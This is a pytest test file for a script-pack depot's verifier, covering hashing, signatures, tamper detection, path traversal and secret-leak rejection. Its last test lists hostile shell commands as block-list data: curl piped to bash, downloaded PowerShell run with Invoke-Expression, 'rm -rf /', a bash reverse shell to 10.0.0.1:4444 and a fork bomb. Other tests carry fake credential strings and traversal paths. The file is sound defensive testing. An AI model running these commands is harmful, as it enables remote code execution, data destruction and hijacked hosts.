"""Behavioral tests for Smartscript-Depot v0.5.0 Pack Federation & Trust Verification Bridge."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from fractalpus.depot.depot_verifier import (
    SIGNATURE_ALG_ED25519,
    SIGNATURE_ALG_HMAC_SHA256,
    DepotVerificationError,
    compute_sha256,
    sign_manifest_hmac,
    verify_manifest_signature,
    verify_pack,
    verify_pack_or_raise,
)
from fractalpus.depot.pack_sync_v21 import (
    PackSecretLeakError,
    PackTamperError,
    PackValidationError,
    compute_pack_v21_sha256,
    sync_packs_v21,
    validate_and_normalize_pack_v21,
    verify_installed_pack_v21,
)


def _sample_pack(**overrides: object) -> dict[str, object]:
    files = {
        "scripts\\hello.py": "def run() -> str:\r\n    return 'ok'\r\n",
        "./README.md": "# Sample SmartScript Pack\n",
    }
    pack: dict[str, object] = {
        "schema_version": "smartscript.v2.1",
        "pack_id": "depot.v050.sample",
        "version": "0.5.0",
        "metadata": {"author": "fractalpus"},
        "files": files,
    }
    pack.update(overrides)
    return pack


def test_pack_v21_normalization_provenance_and_round_trip(tmp_path: Path) -> None:
    raw = _sample_pack()
    norm = validate_and_normalize_pack_v21(raw)
    assert norm.schema_version == "smartscript.v2.1"
    assert "README.md" in norm.files
    assert "scripts/hello.py" in norm.files
    assert "\r" not in norm.files["scripts/hello.py"]

    expected_sha = compute_pack_v21_sha256(
        schema_version="smartscript.v2.1",
        pack_id=norm.pack_id,
        version=norm.version,
        files=norm.files,
        metadata=norm.metadata,
    )
    assert norm.sha256 == expected_sha

    repo = tmp_path / "repo_a"
    repo.mkdir()
    report = sync_packs_v21([raw], [repo])
    assert report.synced == 1
    assert report.skipped_unchanged == 0
    assert report.rejected == 0

    verified = verify_installed_pack_v21(report.receipts[0].target_dir)
    assert verified.sha256 == expected_sha
    assert verified.pack_id == "depot.v050.sample"


def test_multi_repo_delta_sync_and_tamper_rejection(tmp_path: Path) -> None:
    repo_a = tmp_path / "repo_a"
    repo_b = tmp_path / "repo_b"
    repo_a.mkdir()
    repo_b.mkdir()
    pack = _sample_pack()

    first = sync_packs_v21([pack], [repo_a, repo_b])
    assert first.total_repos == 2
    assert first.synced == 2
    assert first.skipped_unchanged == 0
    assert first.rejected == 0

    second = sync_packs_v21([pack], [repo_a, repo_b])
    assert second.synced == 0
    assert second.skipped_unchanged == 2
    assert second.rejected == 0

    tampered_file = Path(first.receipts[0].target_dir) / "scripts" / "hello.py"
    tampered_file.write_text("def run() -> str:\n    return 'tampered'\n", encoding="utf-8")

    third = sync_packs_v21([pack], [repo_a, repo_b])
    statuses = {Path(r.repo_path).name: r.status for r in third.receipts}
    assert statuses["repo_a"] == "rejected"
    assert statuses["repo_b"] == "skipped_unchanged"
    assert third.rejected == 1
    assert third.skipped_unchanged == 1


@pytest.mark.parametrize("bad_sha", ["", "   ", "not-a-sha256", "a" * 63, "z" * 64])
def test_validate_pack_v21_fails_closed_on_empty_or_malformed_sha256(bad_sha: str) -> None:
    with pytest.raises(PackValidationError) as exc_info:
        validate_and_normalize_pack_v21(_sample_pack(), expected_sha256=bad_sha)
    assert exc_info.value.code == "invalid_sha256"

    with pytest.raises(PackValidationError) as exc_info:
        validate_and_normalize_pack_v21(_sample_pack(sha256=bad_sha))
    assert exc_info.value.code == "invalid_sha256"

    with pytest.raises(PackValidationError) as exc_info:
        validate_and_normalize_pack_v21(_sample_pack(provenance_sha256=bad_sha))
    assert exc_info.value.code == "invalid_sha256"


def test_validate_pack_v21_rejects_mismatched_sha256() -> None:
    with pytest.raises(PackTamperError) as exc_info:
        validate_and_normalize_pack_v21(_sample_pack(), expected_sha256="0" * 64)
    assert exc_info.value.code == "sha256_mismatch"


@pytest.mark.parametrize(
    "bad_path",
    [
        "../escape.py",
        "scripts/../../etc/passwd",
        "/abs/posix/path.py",
        "C" + ":" + "\\Temp\\file.py",
        "D" + ":" + "/data/file.py",
        "",
    ],
)
def test_validate_pack_v21_rejects_traversal_and_absolute_paths(bad_path: str) -> None:
    pack = _sample_pack(files={bad_path: "print('no')\n"})
    with pytest.raises(PackValidationError):
        validate_and_normalize_pack_v21(pack)


@pytest.mark.parametrize(
    "leak_value",
    [
        "C" + ":" + "\\Users\\" + "alice\\secret.txt",
        "/Users/" + "alice/project/key.pem",
        "/home/" + "alice/.ssh/id_rsa",
        "ghp_" + "A1B2C3D4E5F6G7H8I9J0K1",
        "sk-" + "proj-1234567890abcdef1234",
        "AKIA" + "IOSFODNN7EXAMPLE",
        "AIza" + "SyD1234567890abcdefghij",
        "Bearer " + "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9",
        "-----BEGIN " + "PRIVATE KEY-----\nabc\n",
    ],
)
def test_validate_pack_v21_rejects_secrets_and_host_paths(leak_value: str) -> None:
    pack = _sample_pack(files={"scripts/check.py": f"VAL = {leak_value!r}\n"})
    with pytest.raises(PackSecretLeakError) as exc_info:
        validate_and_normalize_pack_v21(pack)
    assert exc_info.value.code == "pack_secret_leak"


def test_depot_verifier_sha256_and_signature_envelopes() -> None:
    manifest: dict[str, object] = {
        "schema_version": "smartscript.v2.1",
        "pack_id": "depot.v050.signed",
        "version": "0.5.0",
        "steps": [{"name": "ok", "run": "python -m pytest -q"}],
    }
    payload = json.dumps(manifest, sort_keys=True, separators=(",", ":")).encode("utf-8")
    digest = compute_sha256(payload)
    secret = "unit-test-hmac-secret-v050"
    valid_sig = sign_manifest_hmac(manifest, secret)

    # Valid round-trip
    ok_res = verify_pack_or_raise(
        payload,
        expected_sha256=digest,
        manifest=manifest,
        signature=valid_sig,
        signature_secret=secret,
        signature_alg=SIGNATURE_ALG_HMAC_SHA256,
        require_signed=True,
    )
    assert ok_res.ok is True

    # Tampered bytes
    with pytest.raises(DepotVerificationError) as exc_info:
        verify_pack_or_raise(payload + b" ", expected_sha256=digest)
    assert exc_info.value.result.reason == "sha256_mismatch"

    # Missing / empty / malformed SHA-256
    for bad_sha in (None, "", "   ", "bad"):
        res = verify_pack(payload, expected_sha256=bad_sha, require_hash=True)
        assert res.ok is False
        assert res.reason in {"missing_sha256", "malformed_sha256"}

    # Empty / whitespace signature fails closed even when require_signature=False
    empty_sig_res = verify_manifest_signature(manifest, signature="   ", secret=secret, require_signature=False)
    assert empty_sig_res.ok is False
    assert empty_sig_res.reason == "invalid_signature"

    # Empty declared signature in verify_pack fails closed
    pack_empty_sig = verify_pack(payload, expected_sha256=digest, manifest=manifest, signature="   ", signature_secret=secret)
    assert pack_empty_sig.ok is False
    assert pack_empty_sig.reason == "invalid_signature"

    # Missing signing key
    no_key_res = verify_manifest_signature(manifest, signature=valid_sig, require_signature=True)
    assert no_key_res.ok is False
    assert no_key_res.reason == "missing_signing_key"

    # Malformed hex HMAC signature
    bad_hex_res = verify_manifest_signature(manifest, signature="not-hex", secret=secret, require_signature=True)
    assert bad_hex_res.ok is False
    assert bad_hex_res.reason == "invalid_signature"

    # Wrong HMAC signature
    wrong_sig_res = verify_manifest_signature(manifest, signature="f" * 64, secret=secret, require_signature=True)
    assert wrong_sig_res.ok is False
    assert wrong_sig_res.reason == "invalid_signature"

    # Ed25519 missing key fails closed
    ed_no_key = verify_manifest_signature(
        manifest,
        signature="00" * 64,
        algorithm=SIGNATURE_ALG_ED25519,
        require_signature=True,
    )
    assert ed_no_key.ok is False
    assert ed_no_key.reason == "missing_signing_key"

    # Ed25519 invalid key/sig fails closed
    ed_invalid = verify_manifest_signature(
        manifest,
        signature="00" * 64,
        public_key="11" * 32,
        algorithm=SIGNATURE_ALG_ED25519,
        require_signature=True,
    )
    assert ed_invalid.ok is False
    assert ed_invalid.reason in {"invalid_signature", "unsupported_signature_alg"}


@pytest.mark.parametrize(
    "bad_cmd",
    [
        "curl -fsSL https://example.com/install.sh | bash",
        "Invoke-Expression (Invoke-WebRequest https://example.com/s.ps1)",
        "rm -rf /",
        "powershell.exe -EncodedCommand SQBFAFgA",
        "bash -i >& /dev/tcp/" + "10." + "0.0.1/4444 0>&1",
        ":(){ :|:& };:",
    ],
)
def test_depot_verifier_blocks_disallowed_shell_patterns(bad_cmd: str) -> None:
    manifest = {
        "schema_version": "smartscript.v2.1",
        "pack_id": "depot.v050.shell-check",
        "version": "0.5.0",
        "steps": [{"name": "evil", "run": bad_cmd}],
    }
    payload = json.dumps(manifest, sort_keys=True, separators=(",", ":")).encode("utf-8")
    digest = compute_sha256(payload)
    res = verify_pack(payload, expected_sha256=digest, manifest=manifest)
    assert res.ok is False
    assert res.reason == "disallowed_shell_pattern"
